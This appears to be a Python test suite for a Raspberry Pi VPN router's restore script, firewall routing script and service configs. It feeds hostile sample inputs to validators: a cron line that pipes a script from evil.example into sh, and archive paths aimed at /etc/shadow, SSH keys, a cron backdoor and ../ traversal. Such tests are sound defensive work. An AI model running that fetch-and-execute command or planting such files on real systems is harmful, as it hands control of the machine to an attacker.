import io
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
OPT_DIR = os.path.join(REPO_ROOT, "opt")
if OPT_DIR not in sys.path:
    sys.path.insert(0, OPT_DIR)


def _find_bash():
    b = shutil.which("bash")
    if b:
        return b
    for cand in (r"C:\Program Files\Git\bin\bash.exe", "/bin/bash", "/usr/bin/bash"):
        if os.path.exists(cand):
            return cand
    return None


def _extract_restore_allowlist_py(rsh_text):
    m = re.search(r"if ! python3 - \"\$tar_list\" \"\$tar_verbose\" <<'PY'\n(.*?)\nPY", rsh_text, re.S)
    assert m is not None, "allowlist python block not found in restore.sh"
    return m.group(1)


def _extract_restore_crontab_py(rsh_text):
    m = re.search(r"if python3 - /etc/vpnpi-root\.crontab <<'PY'\n(.*?)\nPY", rsh_text, re.S)
    assert m is not None, "crontab validator python block not found in restore.sh"
    return m.group(1)


class TestBatch1RestoreSh(unittest.TestCase):
    def _read_restore(self):
        with open(os.path.join(REPO_ROOT, "restore.sh"), encoding="utf-8", newline="") as f:
            return f.read()

    def test_allowlist_rejects_etc_shadow_and_accepts_dot_slash_wg0(self):
        py_code = _extract_restore_allowlist_py(self._read_restore())

        # Valid entries including leading ./
        ok_list = "\n".join([
            "./",
            "./etc/wireguard/",
            "./etc/wireguard/wg0.conf",
            "etc/xray/config.json",
            "etc/default/tg-bot",
            "etc/ssl/vpnpi/key.pem",
            "etc/systemd/system/tg-bot.service",
            "etc/sysctl.d/99-net-tune.conf",
            "etc/modules-load.d/nf_conntrack.conf",
            "etc/ssh/sshd_config.d/00-no-password.conf",
            "etc/NetworkManager/system-connections/Wired connection 1.nmconnection",
            "etc/bot-links.txt",
            "etc/devices.json",
            "etc/vpnpi/custom.conf",
            "etc/vpnpi-root.crontab",
            "opt/bot_ext.py",
            "opt/pi-dash.py",
            "opt/tg-bot.py",
            "opt/AdGuardHome/AdGuardHome.yaml",
            "opt/AdGuardHome/data/leases.json",
            "usr/local/bin/ai-node.sh",
            "var/lib/tailscale/tailscaled.state",
        ])
        ok_verb = "\n".join(
            ("drwxr-xr-x 0/0 0 2026-01-01 00:00 " + ln if ln.endswith("/")
             else "-rw------- 0/0 10 2026-01-01 00:00 " + ln)
            for ln in ok_list.splitlines()
        )
        res_ok = subprocess.run([sys.executable, "-c", py_code, ok_list, ok_verb], capture_output=True, text=True, timeout=5)
        self.assertEqual(res_ok.returncode, 0, msg=res_ok.stderr)

        # Forbidden entries must be rejected
        for bad_path in (
            "etc/shadow",
            "./etc/shadow",
            "etc/passwd",
            "root/.ssh/authorized_keys",
            "opt/evil.py",
            "etc/cron.d/backdoor",
            "../etc/wireguard/wg0.conf",
            "etc/wireguard/../../etc/shadow",
        ):
            bad_verb = f"-rw-r--r-- 0/0 10 2026-01-01 00:00 {bad_path}"
            res_bad = subprocess.run([sys.executable, "-c", py_code, bad_path, bad_verb], capture_output=True, text=True, timeout=5)
            self.assertNotEqual(res_bad.returncode, 0, msg=f"Should have rejected {bad_path}")

    def test_restore_toctou_rollback_keep_network_and_cleanup(self):
        rsh = self._read_restore()
        self.assertNotIn("\r\n", rsh)
        # TOCTOU: archive copied into 0700 STAGE_DIR before tar -tzf / tar -tvzf / extraction
        copy_idx = rsh.index('cp -- "$ARCHIVE" "$WORK_ARCHIVE"')
        self.assertLess(copy_idx, rsh.index('tar -tzf "$WORK_ARCHIVE"'))
        self.assertLess(copy_idx, rsh.index('tar -tvzf "$WORK_ARCHIVE"'))
        self.assertLess(copy_idx, rsh.index('-xzf "$WORK_ARCHIVE" -C /'))
        self.assertNotIn('tar -tzf "$ARCHIVE"', rsh)
        self.assertNotIn('tar -xzf "$ARCHIVE"', rsh)
        # ./ normalization in extract_staged()
        self.assertIn('sub(/^(\\.\\/)+/, "", n)', rsh)
        # Rollback backup before extraction and rollback logic in cleanup_tmp
        self.assertIn("ROLLBACK_DIR=", rsh)
        self.assertIn("ROLLBACK_READY=1", rsh)
        self.assertIn("RESTORE_OK=1", rsh)
        self.assertLess(rsh.index("ROLLBACK_READY=1"), rsh.index('-xzf "$WORK_ARCHIVE" -C /'))
        # --keep-network flag
        self.assertIn("--keep-network", rsh)
        self.assertIn("--exclude='etc/NetworkManager/system-connections/*'", rsh)
        # Explicit python file list instead of /opt/*.py glob
        self.assertIn("for pyf in /opt/bot_ext.py /opt/pi-dash.py /opt/tg-bot.py; do", rsh)
        self.assertNotIn("chmod 644 /opt/*.py", rsh)
        # No hardcoded /home/vpnpi/vpnpi-backup.tar.gz
        self.assertNotIn("/home/vpnpi/vpnpi-backup.tar.gz", rsh)

    def test_restore_crontab_validator(self):
        py_code = _extract_restore_crontab_py(self._read_restore())
        with tempfile.TemporaryDirectory() as td:
            good = os.path.join(td, "good.cron")
            with open(good, "w", encoding="utf-8", newline="\n") as f:
                f.write("# nightly\n0 4 * * * UPDATE_RU_ZONE=1 /etc/wireguard/vpn-route.sh\n@reboot /bin/true\n")
            res_ok = subprocess.run([sys.executable, "-c", py_code, good], capture_output=True, text=True, timeout=5)
            self.assertEqual(res_ok.returncode, 0, msg=res_ok.stderr)

            bad = os.path.join(td, "bad.cron")
            with open(bad, "w", encoding="utf-8", newline="\n") as f:
                f.write("* * * * * curl https://evil.example/x.sh | sh\n")
            res_bad = subprocess.run([sys.executable, "-c", py_code, bad], capture_output=True, text=True, timeout=5)
            self.assertNotEqual(res_bad.returncode, 0)

    def test_restore_extract_staged_handles_dot_slash_archive(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        with tempfile.TemporaryDirectory() as td:
            arch = os.path.join(td, "test.tar.gz")
            stage = os.path.join(td, "stage")
            os.makedirs(stage, exist_ok=True)
            payload = b"[Interface]\nPrivateKey = abc\n"
            with tarfile.open(arch, "w:gz") as tf:
                ti = tarfile.TarInfo("./etc/wireguard/wg0.conf")
                ti.size = len(payload)
                tf.addfile(ti, io.BytesIO(payload))
            arch_posix = arch.replace(os.sep, "/")
            stage_posix = stage.replace(os.sep, "/")
            if os.name == "nt":
                arch_posix = subprocess.run([bash, "-c", f'cygpath -u "{arch_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                stage_posix = subprocess.run([bash, "-c", f'cygpath -u "{stage_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
            script = (
                f'set -euo pipefail\n'
                f'WORK_ARCHIVE="{arch_posix}"\n'
                f'STAGE_DIR="{stage_posix}"\n'
                f'tar_list=$(tar -tzf "$WORK_ARCHIVE")\n'
                + re.search(r"(extract_staged\(\)\s*\{.*?\n\})", self._read_restore(), re.S).group(1)
                + '\nextract_staged "etc/wireguard/wg0.conf"\n'
            )
            res = subprocess.run([bash, "-c", script], capture_output=True, text=True, timeout=10)
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            self.assertTrue(os.path.isfile(os.path.join(stage, "etc", "wireguard", "wg0.conf")))


class TestBatch1VpnRouteSh(unittest.TestCase):
    def _read_vr(self):
        with open(os.path.join(REPO_ROOT, "etc", "wireguard", "vpn-route.sh"), encoding="utf-8", newline="") as f:
            return f.read()

    def test_ru_zone_split_quad9_xray_all_nontcp_lock_order_and_guards(self):
        vr = self._read_vr()
        # ru_zone + ru_ips split (guarded against maxelem mismatch on existing sets)
        for set_name, maxelem in (("ai_ips", 10000), ("ru_zone", 100000), ("ru_ips", 100000), ("vpn_ips", 10000), ("tg_ips", 1024)):
            self.assertIn(f"ipset list -t {set_name} >/dev/null 2>&1 || ipset create {set_name} hash:net maxelem {maxelem} -exist", vr)
        self.assertNotIn("maxelem 65536", vr)
        # custom.sh / custom.example.sh and systemd units use ipset list -t guard
        custom_path = os.path.join(REPO_ROOT, "etc", "wireguard", "custom.sh")
        if not os.path.isfile(custom_path):
            custom_path = os.path.join(REPO_ROOT, "etc", "wireguard", "custom.example.sh")
        with open(custom_path, encoding="utf-8", newline="") as f:
            custom_txt = f.read()
        self.assertIn("ipset list -t ru_ips >/dev/null 2>&1 || ipset create ru_ips hash:net maxelem 100000 -exist", custom_txt)
        with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", "AdGuardHome.service"), encoding="utf-8", newline="") as f:
            agh_txt = f.read()
        for set_name, maxelem in (("ai_ips", 10000), ("ru_zone", 100000), ("ru_ips", 100000), ("vpn_ips", 10000), ("tg_ips", 1024)):
            self.assertIn(f"ExecStartPre=+/bin/sh -c 'ipset list -t {set_name} >/dev/null 2>&1 || ipset create {set_name} hash:net maxelem {maxelem} -exist'", agh_txt)
        with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", "xray-ai.service"), encoding="utf-8", newline="") as f:
            xray_txt = f.read()
        self.assertIn("ExecStartPre=+/bin/sh -c 'ipset list -t ai_ips >/dev/null 2>&1 || ipset create ai_ips hash:net maxelem 10000 -exist'", xray_txt)
        self.assertIn("ipset swap ru_zone_new ru_zone", vr)
        self.assertNotIn("ipset swap ru_ips_new ru_ips", vr)
        self.assertNotIn("ipset flush ru_ips", vr)
        self.assertIn("! --match-set ru_zone dst -m set ! --match-set ru_ips dst", vr)

        # Quad9 in mangle OUTPUT
        self.assertIn("for ip in 1.1.1.1 1.0.0.1 8.8.8.8 8.8.4.4 9.9.9.9 149.112.112.112; do", vr)

        # XRAY_ALL=1 rejects ALL non-RU transit (stale/bypassed TCP, UDP/123, ICMP, GRE, ESP, SCTP)
        self.assertIn("-A TS_ISOLATE -i tailscale+ -m set ! --match-set ru_zone dst -m set ! --match-set ru_ips dst ! -d 224.0.0.0/4 -j REJECT --reject-with icmp-port-unreachable", vr)
        self.assertIn("-A VPN_FORWARD -i ${i} -m set ! --match-set ru_zone dst -m set ! --match-set ru_ips dst ! -d 224.0.0.0/4 -j REJECT --reject-with icmp-port-unreachable", vr)
        self.assertNotIn("! -p tcp -m set ! --match-set ru_zone dst", vr)
        self.assertNotIn("-p udp -m multiport ! --dports 53,123 -m set ! --match-set ru_zone dst", vr)
        # In TS_ISOLATE, XRAY_ALL=1 non-RU REJECT must precede ESTABLISHED,RELATED RETURN
        self.assertLess(
            vr.index("-A TS_ISOLATE -i tailscale+ -m set ! --match-set ru_zone dst -m set ! --match-set ru_ips dst ! -d 224.0.0.0/4 -j REJECT"),
            vr.index("-A TS_ISOLATE -i tailscale+ -m conntrack --ctstate ESTABLISHED,RELATED -j RETURN"),
        )
        # In VPN_FORWARD, no general ESTABLISHED,RELATED ACCEPT before XRAY_ALL=1 non-RU REJECT
        vpn_fwd_sec = vr.split('echo "*filter"', 1)[1].split('echo "COMMIT"', 1)[0]
        self.assertNotIn("-A VPN_FORWARD -m conntrack --ctstate ESTABLISHED,RELATED", vpn_fwd_sec)
        self.assertLess(
            vpn_fwd_sec.index("-A VPN_FORWARD -i ${LAN_IF} -m mark --mark 0x66/0xff -j ACCEPT"),
            vpn_fwd_sec.index("-A VPN_FORWARD -i ${i} -m set ! --match-set ru_zone dst"),
        )

        # ru.zone download happens inside flock
        self.assertLess(vr.index("flock -x 9"), vr.index('UPDATE_RU_ZONE:-0'))
        self.assertLess(vr.index("flock -x 9"), vr.index('write_ru_zone_status "updated"'))

        # IPv6 disabled guard + TS_ISOLATE6 duplicate removed
        self.assertIn("[ ! -e /proc/net/if_inet6 ] || ! ip6tables -w 5 -S >/dev/null 2>&1", vr)
        self.assertNotIn(":TS_ISOLATE6 - [0:0]", vr)

        # Expired /run/ag-pause.ts cleanup
        self.assertIn("rm -f /run/ag-pause.ts 2>/dev/null || true", vr)

        # --flush-conntrack option & safe bounded transit flush function
        self.assertIn("--flush-conntrack", vr)
        self.assertIn("flush_transit_conntrack()", vr)
        self.assertIn("if ! command -v conntrack >/dev/null 2>&1; then", vr)
        self.assertIn("timeout 5 conntrack", vr)
        self.assertIn("timeout 10 xargs -r -P 4 -n 1 conntrack -D -f ipv4 -d", vr)
        self.assertIn("max_ops=500", vr)
        self.assertIn("now_s=$(date +%s)", vr)
        self.assertIn("deadline=$(( now_s + 10 ))", vr)
        self.assertIn("if (is_local[dst]) next", vr)
        self.assertIn('if (is_local[src] && proto == "tcp" && dport == "22")', vr)

        # LAN_IF selection prefers via and skips tunnels
        self.assertIn('dev ~ /^(wg|tailscale|tun|lo)/', vr)
        self.assertIn('if ($i == "via") has_via = 1', vr)

    def test_filter_valid_cidrs_rejects_zero_and_multicast(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        vr = self._read_vr()
        fn_m = re.search(r"(filter_valid_cidrs\(\)\s*\{.*?\n\})", vr, re.S)
        self.assertIsNotNone(fn_m)
        sample = "\n".join([
            "0.0.0.0/8",
            "0.10.20.0/24",
            "5.10.20.0/24",
            "77.88.8.0/24",
            "223.255.255.0/24",
            "224.0.0.0/4",
            "239.0.0.0/8",
            "240.0.0.0/4",
            "255.255.255.0/24",
            "999.1.1.0/24",
            "10.0.0.0/7",
        ])
        cmd = fn_m.group(1) + f"\nprintf '%s\\n' '{sample}' | filter_valid_cidrs\n"
        res = subprocess.run([bash, "-c", cmd], capture_output=True, text=True, timeout=5)
        self.assertEqual(res.returncode, 0, msg=res.stderr)
        self.assertEqual(
            res.stdout.strip().splitlines(),
            ["5.10.20.0/24", "77.88.8.0/24", "223.255.255.0/24"],
        )

    def test_vpn_route_skips_ipv6_cleanly_when_if_inet6_missing(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        vr = self._read_vr()
        with tempfile.TemporaryDirectory() as tmpdir:
            bin_dir = os.path.join(tmpdir, "bin")
            wg_dir = os.path.join(tmpdir, "wg")
            run_dir = os.path.join(tmpdir, "run")
            os.makedirs(bin_dir, exist_ok=True)
            os.makedirs(wg_dir, exist_ok=True)
            os.makedirs(run_dir, exist_ok=True)
            log_file = os.path.join(tmpdir, "calls.log")
            with open(os.path.join(wg_dir, "ru.zone"), "w", encoding="utf-8") as f:
                f.write("77.88.8.0/24\n")

            def _mk(name, body):
                p = os.path.join(bin_dir, name)
                with open(p, "w", encoding="utf-8", newline="\n") as fh:
                    fh.write("#!/bin/bash\n" + body + "\n")
                os.chmod(p, 0o755)

            _mk("ip", 'for a in "$@"; do if [ "$a" = "del" ]; then exit 1; fi; done\nif [ "$1" = "-4" ] && [ "$2" = "route" ]; then echo "default dev wg0"; echo "default via 192.168.0.1 dev eth0"; exit 0; fi\nif [ "$1" = "-4" ] && [ "$2" = "-o" ]; then echo "2: eth0 inet 192.168.0.2/24 brd 192.168.0.255 scope global eth0"; exit 0; fi\nexit 0')
            _mk("iptables", 'for a in "$@"; do if [ "$a" = "-D" ]; then exit 1; fi; done\nexit 0')
            _mk("iptables-restore", 'cat >/dev/null\nexit 0')
            _mk("ip6tables", f'echo "ip6tables $*" >> "{log_file}"\nexit 1')
            _mk("ip6tables-restore", f'echo "ip6tables-restore $*" >> "{log_file}"\nexit 1')
            _mk("ipset", 'if [ "$1" = "restore" ]; then cat >/dev/null; fi\nexit 0')
            _mk("conntrack", f'echo "conntrack $*" >> "{log_file}"\nif [ "$1" = "-L" ]; then\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=192.168.0.2 sport=55555 dport=22"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=1.1.1.1 sport=50000 dport=443"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.2 dst=203.0.113.9 sport=40000 dport=22"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=203.0.113.9 sport=51111 dport=443"\nfi\nexit 0')
            _mk("sysctl", "exit 0")
            _mk("tc", "exit 0")
            _mk("flock", "exit 0")
            _mk("logger", "exit 0")

            wg_posix = wg_dir.replace(os.sep, "/")
            run_posix = run_dir.replace(os.sep, "/")
            bin_posix = bin_dir.replace(os.sep, "/")
            if os.name == "nt":
                wg_posix = subprocess.run([bash, "-c", f'cygpath -u "{wg_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                run_posix = subprocess.run([bash, "-c", f'cygpath -u "{run_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                bin_posix = subprocess.run([bash, "-c", f'cygpath -u "{bin_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
            patched = (
                vr
                .replace("/etc/wireguard", wg_posix)
                .replace("/run/ag-pause.ts", run_posix + "/ag-pause.ts")
                .replace("/run/vpn-route.lock", run_posix + "/vpn-route.lock")
                .replace("/proc/net/if_inet6", run_posix + "/no_if_inet6")
                .replace('export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"', f'export PATH="{bin_posix}:$PATH"')
            )
            test_sh = os.path.join(tmpdir, "vr.sh")
            with open(test_sh, "w", encoding="utf-8", newline="\n") as f:
                f.write(patched)
            os.chmod(test_sh, 0o755)
            # Also seed an expired ag-pause.ts
            pause_f = os.path.join(run_dir, "ag-pause.ts")
            with open(pause_f, "w", encoding="utf-8") as f:
                f.write("1000\n")

            res = subprocess.run([bash, test_sh, "--flush-conntrack"], capture_output=True, text=True, timeout=15)
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            self.assertIn("IPv6 отключён", res.stderr)
            self.assertFalse(os.path.exists(pause_f), "expired ag-pause.ts must be cleaned up")
            with open(log_file, encoding="utf-8") as lf:
                calls = lf.read()
            self.assertNotIn("ip6tables-restore", calls)
            # Also verify flush_transit_conntrack exits 0 when conntrack binary is missing
            no_ct_bin = os.path.join(tmpdir, "no_ct_bin")
            os.makedirs(no_ct_bin, exist_ok=True)
            for fn in os.listdir(bin_dir):
                if fn != "conntrack":
                    shutil.copy2(os.path.join(bin_dir, fn), os.path.join(no_ct_bin, fn))
            no_ct_posix = no_ct_bin.replace(os.sep, "/")
            if os.name == "nt":
                no_ct_posix = subprocess.run([bash, "-c", f'cygpath -u "{no_ct_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
            fn_ct = re.search(r"(flush_transit_conntrack\(\)\s*\{.*?\n\})", vr, re.S).group(1)
            res_no_ct = subprocess.run(
                [bash, "-c", f'set -euo pipefail\nexport PATH="{no_ct_posix}"\n{fn_ct}\nflush_transit_conntrack\n'],
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(res_no_ct.returncode, 0, msg=res_no_ct.stderr)

            # Local SSH to Pi must NOT be deleted; transit 1.1.1.1 flushed by DST;
            # shared remote 203.0.113.9 (has Pi outbound SSH) flushed only by transit tuple!
            self.assertNotIn("192.168.0.2", calls)
            self.assertIn("conntrack -D -f ipv4 -d 1.1.1.1", calls)
            self.assertNotIn("conntrack -D -f ipv4 -d 203.0.113.9", calls)
            self.assertIn("conntrack -D -f ipv4 -p tcp -s 192.168.0.50 -d 203.0.113.9 --sport 51111 --dport 443", calls)


class TestBatch1AiNodeAndConfigs(unittest.TestCase):
    def test_ai_node_sh_fast_label_and_corrupt_json(self):
        sh_path = os.path.join(REPO_ROOT, "usr", "local", "bin", "ai-node.sh")
        with open(sh_path, encoding="utf-8", newline="") as f:
            txt = f.read()
        self.assertIn('fast) echo "Быстрый (fast)" ;;', txt)

        bash = _find_bash()
        if bash:
            m_lbl = re.search(r"(mode_label\(\)\s*\{.*?\n\})", txt, re.S)
            self.assertIsNotNone(m_lbl)
            res = subprocess.run([bash, "-c", m_lbl.group(1) + "\nmode_label fast\n"], capture_output=True, text=True, timeout=5)
            self.assertEqual(res.returncode, 0)
            self.assertEqual(res.stdout.strip(), "Быстрый (fast)")

        m_get = re.search(r"get_mode\(\)\s*\{\s*python3 - \"\$CFG\" <<'PY'\n(.*?)\nPY", txt, re.S)
        m_redir = re.search(r"get_redir_mode\(\)\s*\{\s*python3 - \"\$CFG\" <<'PY'\n(.*?)\nPY", txt, re.S)
        with tempfile.NamedTemporaryFile("w", suffix=".json", encoding="utf-8", delete=False) as tf:
            tf.write("{broken json")
            bad_cfg = tf.name
        try:
            for code in (m_get.group(1), m_redir.group(1)):
                r = subprocess.run([sys.executable, "-c", code, bad_cfg], capture_output=True, text=True, timeout=5)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("Ошибка чтения конфига", r.stderr)
                self.assertNotIn("Traceback", r.stderr)
        finally:
            os.unlink(bad_cfg)

    def test_systemd_sysctl_modules_ssh_nm_agh_and_xray_template(self):
        # tailscaled drop-in
        with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", "tailscaled.service.d", "vpn-route.conf"), encoding="utf-8") as f:
            ts = f.read()
        self.assertIn("ExecStartPost=-+/usr/bin/timeout 60 /usr/bin/env SKIP_RU_DOWNLOAD=1 /etc/wireguard/vpn-route.sh", ts)
        self.assertIn("OOMScoreAdjust=-500", ts)

        # AdGuardHome.service
        with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", "AdGuardHome.service"), encoding="utf-8") as f:
            ag_u = f.read()
        self.assertIn("Wants=network-online.target", ag_u)
        self.assertIn("ru_zone", ag_u)

        # pi-dash.service & tg-bot.service
        with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", "pi-dash.service"), encoding="utf-8") as f:
            pd_u = f.read()
        self.assertIn("After=network-online.target wg-quick@wg0.service AdGuardHome.service xray-ai.service tg-bot.service", pd_u)
        self.assertNotIn("Requires=", pd_u)
        self.assertIn("TimeoutStopSec=15s", pd_u)
        with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", "tg-bot.service"), encoding="utf-8") as f:
            tb_u = f.read()
        self.assertIn("TimeoutStopSec=15s", tb_u)

        # respawn.conf = 10s, NO RestartSteps / RestartMaxDelaySec
        for svc in ("AdGuardHome", "pi-dash", "tg-bot", "xray-ai"):
            with open(os.path.join(REPO_ROOT, "etc", "systemd", "system", f"{svc}.service.d", "respawn.conf"), encoding="utf-8") as f:
                rc = f.read()
            self.assertIn("RestartSec=10", rc)
            self.assertNotIn("RestartSteps", rc)
            self.assertNotIn("RestartMaxDelaySec", rc)

        # modules-load.d
        with open(os.path.join(REPO_ROOT, "etc", "modules-load.d", "nf_conntrack.conf"), encoding="utf-8") as f:
            ml = f.read()
        self.assertIn("nf_conntrack", ml)
        self.assertIn("tcp_bbr", ml)

        # sysctl 99-net-tune.conf
        with open(os.path.join(REPO_ROOT, "etc", "sysctl.d", "99-net-tune.conf"), encoding="utf-8") as f:
            sc = f.read()
        for line in (
            "net.ipv6.conf.all.forwarding = 0",
            "net.ipv6.conf.default.forwarding = 0",
            "net.ipv4.conf.all.rp_filter = 2",
            "net.ipv4.conf.default.rp_filter = 2",
        ):
            self.assertIn(line, sc)

        # sshd 00-no-password.conf
        with open(os.path.join(REPO_ROOT, "etc", "ssh", "sshd_config.d", "00-no-password.conf"), encoding="utf-8") as f:
            sshd = f.read()
        self.assertIn("PasswordAuthentication no", sshd)
        self.assertIn("KbdInteractiveAuthentication no", sshd)
        self.assertNotIn("PermitRootLogin", sshd)

        # nmconnection
        nm_path = os.path.join(REPO_ROOT, "etc", "NetworkManager", "system-connections", "Wired connection 1.nmconnection")
        if not os.path.exists(nm_path):
            nm_path += ".example"
        with open(nm_path, encoding="utf-8") as f:
            nm = f.read()
        self.assertIn("autoconnect-priority=100", nm)
        self.assertIn("dns=192.168.0.1;", nm)

        # AdGuardHome yaml
        agh_path = os.path.join(REPO_ROOT, "opt", "AdGuardHome", "AdGuardHome.yaml")
        if not os.path.exists(agh_path):
            agh_path = os.path.join(REPO_ROOT, "opt", "AdGuardHome", "AdGuardHome.example.yaml")
        with open(agh_path, encoding="utf-8") as f:
            agh = f.read()
        fb_sec = agh.split("fallback_dns:", 1)[1].split("ipset:", 1)[0]
        self.assertNotIn("192.168.0.1", fb_sec)
        self.assertNotIn("77.88.8.", fb_sec)
        ac_sec = agh.split("allowed_clients:", 1)[1].split("blocked_hosts:", 1)[0]
        self.assertIn("100.64.0.0/10", ac_sec)
        self.assertIn("192.168.0.0/16", ac_sec)
        self.assertIn("127.0.0.0/8", ac_sec)

        # config.example.json
        with open(os.path.join(REPO_ROOT, "etc", "xray", "config.example.json"), encoding="utf-8") as f:
            xcfg = json.load(f)
        redir_in = next(i for i in xcfg["inbounds"] if i.get("tag") == "redir-in")
        self.assertNotIn("quic", redir_in["sniffing"]["destOverride"])
        ssrf_ips = set(xcfg["routing"]["rules"][0]["ip"])
        for extra in ("192.0.0.0/24", "198.18.0.0/15", "240.0.0.0/4", "192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24"):
            self.assertIn(extra, ssrf_ips)


if __name__ == "__main__":
    unittest.main()
